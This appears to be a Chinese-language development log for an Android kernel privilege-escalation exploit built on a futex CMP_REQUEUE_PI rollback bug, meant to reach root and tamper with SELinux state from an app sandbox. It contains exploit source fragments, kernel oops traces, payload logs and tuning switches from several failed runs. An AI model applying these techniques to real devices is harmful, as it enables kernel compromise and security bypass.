5. 剩下未排除且不可控的只有 `uid 10096` 与 `untrusted_app+4 categories`，
   且两者都**没有任何已证实的路径**连到崩点。

⇒ 方向选择只剩三条，且第一条（考古 base1）已被证伪：
- 接受 Shizuku 作为 app 的 root 通道（gl268 在 shell 域 3-0，工程现成）；
- 继续在 uid/label 上做内核级深挖（无已知语义路径，前景不明）；
- 收在此处，把今天的排除清单当作基线。

---

# 2026-10-25 01:1x ★★★ app298：关掉票数门后崩点第三次迁移，且 oops 指出"waiter->lock 是垃圾"

## 起因：app293 的池只有 3 个，撞上 `walk_seq + 2 > g_owner_count` 的重建

`main.c:882`：

```c
if (g_owner_count >= 2 && g_walk_seq + 2 > g_owner_count) {
  pr_info("owner pool exhausted (walk_seq=%d of %d) -- rebuilding ...");
  gl_build_owner_pool();      /* ← 这一次重建本身就是一次新的 CVE 触发 */
}
```

- app293（池 3、walk_seq=2）：`4 > 3` ⇒ 重建 ⇒ 崩。
- res287（池 7、walk_seq=2）：`4 > 7` false ⇒ **从未重建** ⇒ 成功。

而池为什么只有 3：W2 前 6 次 leak 里 86/74/91 votes 被补丁 0026 的票数门（默认 256）拒掉。
⇒ 单变量：`GHOSTLOCK_LEAK_MIN_VOTES=0`（`thr > 0` 才是门，日志也提示 `=0 disables`）。

## 结果：崩点又变了（决定性）

```
pc : rb_erase+0x24/0x334
lr : rt_mutex_adjust_prio_chain+0x5a4/0x14c0
Call trace:
  rb_erase+0x24
  rt_mutex_adjust_pi+0x174
  __sched_setscheduler+0xdf8/0x1144
  __do_sys_sched_setattr+0x244/0x3c8     ← 我们自己的线程调 sched_setattr
Unable to handle ... at 00090021f8e10119 / FSC=0x04 level 0 translation fault
x26: ffffff8049f49200   ← 被 adjust 的真实 task（slab，物理 ~1.24 GB）
x0 : ffffffc024f1bb18   ← rb_erase 的 node，在内核栈（rt_waiter）
x1 : ffffff8002897b38   ← rb_erase 的 root = &lock->waiters ⇒ lock = x27
x27: ffffff8002897b30   ← 物理 42.6 MB = __exittext_end + 0x2d57c，既非 task 也非锁
x9 = x10 = 8b090021f8e10109  ← node->rb_left 是垃圾
```

`rb_erase` 反汇编（`work/fw/vmlinux.elf`，`rb_erase=ffffffc008a45748`）逐条对上：

```
+0x4c  ldp  x8, x9, [x0, #0x8]   ; x8=node->rb_right, x9=node->rb_left
+0x58  ldr  x10, [x8, #0x10]
+0x6c  ldr  x10, [x10, #0x10]    ; <-- Code 里的 (f940094a)，崩在这里
```

## 判读

1. **崩点家族第三次迁移**：`+0x1b0`(x27=0) / `+0x1364`(BUG_ON) / **`rb_erase+0x24`(erase 坏节点)**。
   说明 `LEAK_MIN_VOTES=0` 确实改变了行为，不是无效改动。
2. **触发者是我们自己的 `sched_setattr`**（`__do_sys_sched_setattr`），不是外来的 sched 操作
   —— 与 `+0x1b0` 那次（`__sched_setscheduler → rt_mutex_adjust_pi`）同一入口。
3. **`rt_mutex_adjust_pi` 处理的是一个真实 task**（`ffffff8049f49200`，slab 上），
   而它的 `pi_blocked_on` 指向内核栈上的 rt_waiter，该 waiter 的 `lock` 字段
   **是 `ffffff8002897b30`（内核映像尾部垃圾），不是我们的 fake_lock**
   （我们的 fake_lock 形如 `ffffff80<leaked mm>+0x330`）。
   ⇒ 这是 memory 里记的 `+0x1b0` 家族（"`waiter->lock` 被清零/改写，盖章线程被抢占"）
   的第三种取值：0 → 别人的锁 → 内核映像垃圾。
4. **因此本次不是"锁选错了"，而是"我们盖的章在 walk 读到之前就被改了"**。
   `MCAST_RESTAMP` 修不了（memory 2026-10-21 已结案）。

## 本次没拿到的判据（取证缺陷，必须先修）

`payload.log` 只有 58 行、止于 `[settle] +70.0s`，而 panic 在 boot 389 s
（`settle` 的 cap 180 s + W1/W2 约 20 s，时间对得上）。
`gl_log_write()` 是 `open(O_APPEND)→write→close`，**无 fsync** ⇒ panic 时 page cache 脏页丢失，
崩前约 110 s 的日志（含 `owner pool: N tasks`、有无 `rebuilding`、W1/W2 全部细节）全部丢失。
`hot.sh` 每 5 s 的 `run-as cat` 读到的是**最后一次成功快照**，也停在 +70 s。

⇒ 下一发之前必须先把 payload 日志做成"增量累积 + 崩溃不丢"，
否则每次 app 域实验都只能看到 oops、看不到阶段，等于瞎打。

## 设备状态（本次结束）

`enforce=1`、`pid1=u:r:init:s0`、`pid2=u:r:kernel:s0`、`system_server=u:r:system_server:s0`、
`self=u:r:shell:s0`、`setprop rc=0`、`dmg=0`（无 `called before initial load_policy`）。
`ro.boot.bootreason = kernel_panic,oops:_fatal_exception`（本次崩溃导致的重启）。

---

# 2026-10-25 01:4x ★★★ app299：同配置两发两个崩点（抽签），而 W1 内部重试 3 次 = 3 个悬垂 waiter

## 取证已修：累积拉取把 58 行变成 460 行

`hot.sh` 现在每次轮询把新增尾部追加进 `rn-$TAG-pay.acc.log`（按字节偏移；文件变短则重置），
结束时累积副本胜出。app299 因此拿到 **460 行**（app298 只有 58 行）。
提交 `79b9456`。

## app298 vs app299（同二进制 gl268probe、同配方 LEAK_MIN_VOTES=0）

| | app298 | app299 |
|---|---|---|
| 崩点 | `rb_erase+0x24`（`lr=rt_mutex_adjust_prio_chain+0x5a4`） | `rt_mutex_adjust_prio_chain+0x1b0` |
| `x27`（lock） | `ffffff8002897b30` = `__exittext_end+0x2d57c`，内核映像尾部垃圾 | `0`（NULL） |
| 入口 | `__do_sys_sched_setattr → __sched_setscheduler` | 同族 |
| 被 adjust 的 task | `ffffff8049f49200`（slab 上真实 task） | `ffffff8058ee6c00` |

⇒ **同一配置两发两个崩点，崩点本身是抽签。** 三者（`+0x1b0`/`+0x1364`/`rb_erase`）同一根：
CMP_REQUEUE_PI 的 EDEADLK 回滚把 rt_waiter 悬垂在 waiter 线程内核栈上（CVE 本体），
之后任何一次 `sched_setattr → rt_mutex_adjust_pi` 走到它，读到 `lock` 的三种可能取值
（0 / 别人的锁 / 内核映像垃圾）就分别崩在三个点。

## ★ 域差异的具体机制（本轮最硬产出）

app299 的 W1 段（累积日志）：

```
W1: SELinux attempt 1/5
slot1 owner == slot0 owner (ffffff8002bc26c0); walk 2 will follow a stale PI link
task override: fake_task=ffffff8002bc26c0 fake_task2=ffffff8002bc26c0   ← 两 slot 同一 init_task
prepare_kernel_page retry 1/12  (新页 ffffff8028804000，仍是同一个 init_task)
prepare_kernel_page retry 2/12  (新页 ffffff8046204000)
prepare_kernel_page ok attempt=3 (新页 ffffff8063434000)
heap spray done → 崩 +0x1b0
```

| | app 域 | shell 域（res287 3-0） |
|---|---|---|
| W1 的 slot0/slot1 | **同一个 init_task** | `ffffff8068edb600` / `ffffff8067253600`，**两个不同 leaked task** |
| W1 prepare 重试 | **3 次** | **1 次**（`ok attempt=1`） |
| W1 内部 CVE 触发次数 | 3 ⇒ 3 个悬垂 waiter | 1 |
| `[slab] whole prepare` | **无**（`mm slab probe unreadable errno=13`） | 有（`mm 852->804 (-48) slabs 54->51`） |

**根因链**：app 域 W1 在 enforcing 期跑 ⇒ (a) `perf_event_open` 被 SELinux 拒 ⇒ owner 池空
⇒ 两个 route slot 都退到 init_task；(b) **读 `/proc/slabinfo` 被拒（errno=13）**
⇒ slab 几何探测失效 ⇒ `prepare_good_kernel_page` 的页闸门更保守 ⇒ 重试 3 次。
每重试一次 = 重新 spray + 重新触发一次 `CMP_REQUEUE_PI`（EDEADLK 回滚）= 在内核栈上多留一个
悬垂 rt_waiter。第三次布防的 walk 踩到前两次的残骸 ⇒ `+0x1b0`。

## 对"app 先走一次 W1 再往下"的准确回答

方向对，但机制不是"分两次 exec"（app292 单发全链同样崩，已证伪）。是两件事叠加：

1. **owner 供给断层**：W1 只能用 init_task（且两 slot 相同，日志明写 `walk 2 will follow a
   stale PI link`）；shizuku 域 W1 一开始就有两个不同的 leaked task。
2. **W1 内部重试放大**：每次 prepare 失败重试都新触发一次 CVE，留下新的悬垂 waiter，
   而重试的诱因是 enforcing 期读不到 `/proc/slabinfo`。

## 下一步（按可测性排序）

1. **让 slab 探测在 app 域不依赖 `/proc/slabinfo`**：payload 已从设备实测得到
   `MM_ORDER=2`（slabinfo `mm_struct 16 objs/4 pages`），可在 slabinfo 不可读时直接使用
   编译期常量并跳过 slab 校验，把 W1 重试次数压回 1。判据：`prepare_kernel_page ok attempt=1`
   且 `[slab] whole prepare` 行恢复（或打一条 `slab probe skipped (denied)`）。
2. 若重试压到 1 后 app 域 W1 能稳定过，再回到 W2 的 owner 池问题（
   `walk_seq+2 > g_owner_count` 的重建）。
3. `LEAK_MIN_VOTES=0` 的配方改动本轮**未取得判据**（崩点在 W1，未走到池报告）；
   下一发取得 `owner pool: N tasks` 后再决定是否保留。

---

# 2026-10-25 02:3x ★ 纠正：W1 重试与 slabinfo 无关，是 `fake_right` byte2 的 50% 抽签

## 我上一轮说错的两条

1. 「app 域读不到 `/proc/slabinfo` ⇒ slab 几何探测失效 ⇒ 页闸门保守 ⇒ 重试多」——**错**。
2. 「下一步让 slab 探测改用编译期常量」——**方向错，作废**。

## 证据（app299 累积日志，逐行）

```
payload waiter@ffffff8028805180 ... value=ffffff8028804100
page ffffff8028804000 stores byte 80 over selinux_state.initialized ...; taking another
prepare_kernel_page retry 1/12
payload waiter@ffffff8046205180 ... value=ffffff8046204100
page ffffff8046204000 stores byte 20 over selinux_state.initialized ...; taking another
prepare_kernel_page retry 2/12
payload waiter@ffffff8063435180 ... value=ffffff8063434100
prepare_kernel_page ok attempt=3
```

`byte2 = (fake_right >> 16) & 0xff`：

| 页 | byte2 | 判 |
|---|---|---|
| `ffffff8028804000` | `0x80` | 偶 ⇒ reject |
| `ffffff8046204000` | `0x20` | 偶 ⇒ reject |
| `ffffff8063434000` | `0x43` | 奇 ⇒ 接受 |

`prepare_good_kernel_page()` 的**唯一**重试判据就是这一条（util.c:2961）：

```c
unsigned byte2 = (unsigned)((fake_right >> 16) & 0xff);
int reject = strict_parity ? ((byte2 & 1) == 0) : (byte2 == 0);
if (stores_init_byte && reject) { ...taking another... } else { return base; }
```

**完全不涉及 slab。**

## slabinfo 到底哪部分会变

| 字段 | 会变吗 | 用途 |
|---|---|---|
| `objsize`(1024) / `objs_per_slab`(16) / `pages_per_slab`(4) / order(2) | **不变**：SLUB `calculate_order()` 在 cache 创建时算一次，只依赖对象大小与 `min_objects = 4*(fls(nr_cpus)+1) = 16`（4 核），**不含内存总量项** | 几何校验 |
| `active_objs` / `num_slabs` | **随时变** | ★ payload 唯一的外部见证：`slabs -1` ⇒ 目标 4 页真的回了 buddy；`slabs 0` ⇒ 没离开，`base` 不可能是我们的页 |

## 但这两类都不需要改，因为 payload 在关键窗口内**故意不读** slabinfo

util.c:2755 的注释（2026-10-01 实测）：

> `mm_slab_probe()` 是 `/proc/slabinfo` 读：`seq_read` 分配 buffer、`slab_seq_show()` 遍历
> 每个 cache，而该 syscall 自己的分配正好从 shaping free 刚建立顺序的 **per-CPU list** 里拿页
> ⇒ 目标 free 不再保证在 LIFO head。实测：几何完美、reclaim 1248 页、prepare ok attempt=1，
> 第一次 walk 仍解引用 stale mm_struct。
> `GHOSTLOCK_DIAG=2` 才把见证打开。

所以 app 域 `mm slab probe unreadable errno=13` **只让 `[slab] whole prepare` 那行消失**，
不影响闸门、不影响重试、不影响攻击。它是"观测缺失"，不是"能力缺失"。

## 真正该做的：这个闸门在 mcast 上无效，而它的代价是每次多一个悬垂 waiter

- 闸门验的是 `fake_right`（pselect 臂的字段）；
- mcast 落地的是节点的 `__rb_parent_color = target - 8`（memory 2026-10-23 已结案）；
- **两者不是同一个数** ⇒ 闸门对 mcast 完全无效，它拒掉的页未必有害；
- 但**每拒一次就多一次 `prepare_kernel_page()` = 多一次 spray + 多一次 PI walk**
  （util.c:3060 注释原文："in the untrusted_app domain every attempt costs another PI walk"）
  ⇒ 多留一个悬垂 rt_waiter。

app299 因此白付了 2 次 CVE 触发。

**可执行改动（零代码、配方级）**：`GHOSTLOCK_INIT_PARITY=0`（代码里现成的 A/B 开关，
松散规则只拒 `byte2 == 0`）。则 `0x80`/`0x20` 两个页都通过 ⇒ W1 `attempt=1`。

判据（同时看）：
1. `prepare_kernel_page ok attempt=1`；
2. `store bytes: 00 41 XX` 的第三字节仍是奇数（mcast 落地值由 `target-8` 决定，与闸门无关）；
3. 事后 `dmg_sig=0`（无 `called before initial load_policy`）、`pid1/pid2/system_server` 标签正常。

**风险与历史教训**：2026-10-02 放松这条规则确实导致过 `initialized=0` 落盘、Bluetooth 死亡
——但那是 **pselect 路线**（落地值就是 `fake_right` 派生）。mcast 路线落地值是 `target-8`，
与 `fake_right` 无关，所以放松不改变落地字节。这条必须由判据 2/3 现场验证，不能只靠推理。

## 因此：唯一确凿的 app/shell 域差异回到 owner

| | app 域 | shell 域 |
|---|---|---|
| W1 slot0/slot1 | **同一 init_task**（`slot1 owner == slot0 owner` 警告） | 两个不同 leaked task |
| W1 重试次数 | app293=1、app299=3 ⇒ **抽签，非域差异** | res287=1 |

---

# 2026-10-25 02:5x app300（INIT_PARITY=0）：崩得更早，闸门不是瓶颈；又收回两条推测

## 判据结果

| 判据 | 结果 |
|---|---|
| (1) `prepare_kernel_page ok attempt=1` | **未取得** —— 日志止于 `[spray] finding futex collisions... +1605ms`，没走到 prepare |
| (2) `store bytes` 第三字节奇数 | 未取得（无该行） |
| (3) `dmg_sig=0` / 标签正常 | **通过**：`enforce=1`、`pid1=init`、`pid2=kernel`、`system_server=system_server`、`self=shell`、`setprop rc=0`、`dmg=0` |

崩点：`rt_mutex_adjust_prio_chain+0x1b0`，`x27=0`，`x0=ffffff804c086c00`。

**⇒ `INIT_PARITY=0` 没有让 W1 更快通过，反而这一发崩在比 app299 更早的位置
（app299 走到 `task override`、+3.4 s；app300 停在 `finding futex collisions`、+1.6 s）。
所以"页奇偶闸门导致的重试"不是 app 域的瓶颈 —— 关掉它不解决问题。**

## 收回推测 1：「池构建留悬垂 waiter」

`gl_owner_leaker()`（main.c:1786）**只做 `perf_find_task()`，完全不触发 CVE**：

```c
uintptr_t t = perf_find_task();
if (t) g_owner_pool[g_owner_count] = t;
g_owner_thread_done = 1;
for (;;) pause();            /* stay alive: the address must keep being valid */
```

`gl_build_owner_pool()` 只是 `pthread_create` 这个 leaker 并等最多 400×20 ms；
`perf_find_task()` 返回 0 时该槽留空、`continue` 下一个。
⇒ enforcing 期 perf 被拒时，代价是 **6 个空转的 pause() 线程 + 池空 ⇒ fallback init_task**，
**不产生任何悬垂 waiter**。所以 app300 的 `+0x1b0` 不是池构建的残留。

## 收回推测 2：「每次 prepare 重试都是一次 CVE 触发」的适用范围

`prepare_kernel_page()` → `spray` + `CMP_REQUEUE_PI`，这一条成立（util.c:3060 注释亦如此说）。
`gl_build_owner_pool()` → 只有 perf，**不成立**。两者不能混为一谈。

## 现在的真实图景

| 位置 | app299 | app300 | shizuku res287 |
|---|---|---|---|
| `finding futex collisions` | 有 | 有（+1605 ms） | 有（+919 ms） |
| `early collision screen 16/7 at 31%` | 有 | **无** | 有 |
| `futex collisions found` | +2869 ms | — | +2430 ms |
| `task override`（W1 布防） | 有 | 无 | 有（两个不同 leaked task） |
| 崩点 | `+0x1b0` x27=0 | `+0x1b0` x27=0 | 不崩 |

⇒ **app300 崩在 kernelsnitch 搜索 futex 碰撞的过程中**，即 `W1` 的 **spray 阶段内部**，
比任何 W1 写入都早。`+0x1b0` 的 `x0=ffffff804c086c00` 是被 `rt_mutex_adjust_pi` 处理的
真实 task（kernelsnitch 自己的线程），其 `pi_blocked_on->lock == 0`。

这与 memory 2026-10-21 的结论一致：**`CMP_REQUEUE_PI` 的 EDEADLK 回滚把 rt_waiter 悬垂在
waiter 线程内核栈上、并把 lock 清 0，这就是 CVE 本体**；kernelsnitch 的碰撞搜索本身就在
大量做 `FUTEX_LOCK_PI`，所以它是最早踩到自己残骸的地方。

## 下一步（可测性最高的一条）

**把 kernelsnitch 的碰撞搜索与 W1 的 spray 分开计时**，并在 app 域与 shell 域逐项对比：
两域在这一段的日志行完全相同（`early collision screen 16/7 at 31%`），但 app300 连这一行都没到
⇒ 差异在"搜索过程中的第 N 次 FUTEX_LOCK_PI 有没有踩到刚被自己留下的悬垂 waiter"。
这与具体域无关，是**同一段代码在不同系统负载下的抽签**。

判据：若在同一构型下连打多发，`early collision screen` 的到达率与
`rt_mutex_adjust_prio_chain+0x1b0` 的出现率呈负相关，则确认是这段的抽签而非配置问题。
在此之前**不应再改配方**（`INIT_PARITY`、`LEAK_MIN_VOTES` 都已被证明不是瓶颈）。
